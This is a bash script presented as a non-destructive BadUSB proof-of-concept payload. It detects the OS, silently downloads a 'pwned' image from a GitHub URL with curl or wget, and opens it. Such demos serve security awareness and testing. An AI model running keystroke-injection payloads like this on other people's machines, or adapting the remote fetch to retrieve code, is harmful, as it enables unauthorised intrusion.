#!/usr/bin/env bash
# PWNED - BadUSB proof-of-concept payload (Linux / macOS)
# Non-destructive. Detects the OS, downloads a demo image and opens it.
# Changes nothing else.

# --- CONFIG (rewritten by config.sh) ---
BASE="https://raw.githubusercontent.com/ewanvnk-coder/badusb-pwntest/main"
# ----------------------------------------

OS="$(uname -s)"
echo ""
echo "  [*] BadUSB demo payload running..."
echo "  [*] OS detected: $OS"
echo "  [*] Downloading proof-of-concept image..."

DIR="$(mktemp -d 2>/dev/null || echo /tmp)"
IMG="$DIR/pwned.png"

fetch() {
    if command -v curl >/dev/null 2>&1; then
        curl -fsSL "$1" -o "$2"
    elif command -v wget >/dev/null 2>&1; then
        wget -q "$1" -O "$2"
    else
        return 1
    fi
}

if fetch "$BASE/pwned.png" "$IMG"; then
    case "$OS" in
        Darwin) open "$IMG" ;;
        Linux)  (xdg-open "$IMG" >/dev/null 2>&1 &) || (eog "$IMG" >/dev/null 2>&1 &) ;;
        *)      echo "  [*] Unsupported OS for auto-open; image at: $IMG" ;;
    esac
    echo "  [+] PWNED. (nothing was changed)"
else
    echo "  [!] Download failed (no curl/wget or no network)."
fi
